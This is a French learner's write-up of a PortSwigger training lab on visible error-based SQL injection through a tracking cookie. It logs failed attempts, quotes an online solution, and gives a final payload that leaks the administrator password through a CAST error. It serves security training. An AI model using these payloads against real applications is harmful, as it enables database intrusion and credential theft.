---
type: writeup
plateforme: PortSwigger
sujet: "[[SQL injection]]"
niveau: practitioner
difficulte: practitioner
statut: a-revoir
aide: Solution
date: 2026-12-05
tags:
  - type/writeup
  - portswigger
---
# Sans titre

> [!question] Objectif du lab
> <!-- colle l'énoncé du lab -->
> This lab contains a SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie. The results of the SQL query are not returned.
> 
> The database contains a different table called `users`, with columns called `username` and `password`. To solve the lab, find a way to leak the password for the `administrator` user, then log in to their account.
> 
## 1. Analyse
- **Fonctionnalité ciblée** : SQL injection via les cookies de tracking 
- **Point d'entrée / paramètre** : Le tracking cookie
- **Hypothèse** : 

## 2. Démarche
<!-- requêtes Burp clés, ce que tu as testé, ce qui n'a PAS marché et pourquoi -->
j'ajoute une `'` afin de voir ce que le site nous retourne 
```http
DgrvMF3AIf9TFiro'
```
![[Pasted image 20261205103657.png]]

Il nous affiche la requêtes SQL avec le type attendu 'char'

Je me dit qu'enfaite je peux potentiellement executer une UNION BASED SQLi :
```SQL
DgrvMF3AIf9TFiro' UNION SELECT password WHERE username='administrator FROM users
```
Ma requête étais mal formé je recommence donc : 
```SQL
DgrvMF3AIf9TFiro' UNION SELECT password FROM users WHERE username='administrator
```

![[Pasted image 20261205103919.png]]
Visibliement ça ne marche toujours pas ! On dirait que la requête est trop longue et qu'il ne la lit pas jusq'au bout il s'arrete a use et pas username

On va donc essayer ce qu'on a vue précedemment avec le `CAST`
```SQL
AND CAST((SELECT password FROM users WHERE username=administrator) AS INT)
```
Ne marche pas 
![[Pasted image 20261205104329.png]]
Il n'arrive toujorus pas à aller jusqu'au bout 
il n'arrive pas à lire apres la position 95 j'ai du mal a interpréter cette erreur. Je comprend pas pourquoi il s'arrete à la position 95 quoi qu'il arrive 
```sql
DgrvMF3AIf9TFiro' AND CAST((SELECT * from users WHERE username=administrator)AS INT)
```
Enfaite quoi qu'il se passe à la position 95 il injecte une `'` je pense qu'il faut se servir de ce mécanisme et donc réduire la requête SQL. 

Je suis aller voir une solution et du coup j'ai pas tout regarder mais il dit ceci : 

#### Step 4: Inject a SELECT Statement

**Payload**:

```http 
TrackingId=xyz' AND CAST((SELECT 1) AS int)--
```

**Response**: Error — `AND` the condition must return a boolean.

Press enter or click to view image in full size

![](https://miro.medium.com/v2/resize:fit:700/1*N8RdsLv3JGE8IG6x-VeyQw.png)

**Lesson**: SQL needs logical expressions in conditions like `AND`. Just using `CAST()` isn't enough—you have to compare its result to something, like `1 = CAST(...)`, to return `TRUE` or `FALSE` and avoid an error.

Donc déjà on voit qu'il faut fermer la requête avec des commentaire, ce que je ne faisais plus depuis les SQLi blind ensuite il nous faut une condition 

La requête suivante est juste : 
```SQL
DgrvMF3AIf9TFiro' AND CAST((SELECT 1) AS int) = '1' --
```
retourne bien un 200

je vais lire toutes la solution afin de voir la méthodologie employé. 

Voici le lien : https://menitasa.medium.com/lab-guide-visible-error-based-sql-injection-7cdc2225d9b4

Après avoir étais voir la solution, j'ai tester : 
```SQL
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```
et ça à marcher 

## 3. Payload / exploit final
```
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

## 4. Pourquoi ça marche
<!-- l'explication côté serveur, avec tes mots -->


## 5. Ce que j'ai appris
- On ferme toujours les requêtes SQLIi avec des commentaire
- lorsqu'on demande un boolean faire une comparaison
- j'avais vue juste il fallait fermer la requête plus tot
- quand on fait une requête sql sur un cookie si il n'est pas important pour la connexion ou autre on peut le suprimer completement ça libère de l'espace pour l'injection
- Souvent les cookies ne sont pas des paramètre protéger par les développeur et les WAF non plus ce sont de bon point d'entrer



- [ ] Note [[SQL injection]] enrichie (variante, payload, détection)
- [ ] 1-2 flashcards ajoutées

> [!info] Propriété `aide` : `seul` · `indice` · `solution` — sois honnête, les labs non faits seul reviennent dans « À refaire » sur [[PortSwigger]].

## Flashcards
#flashcards/web

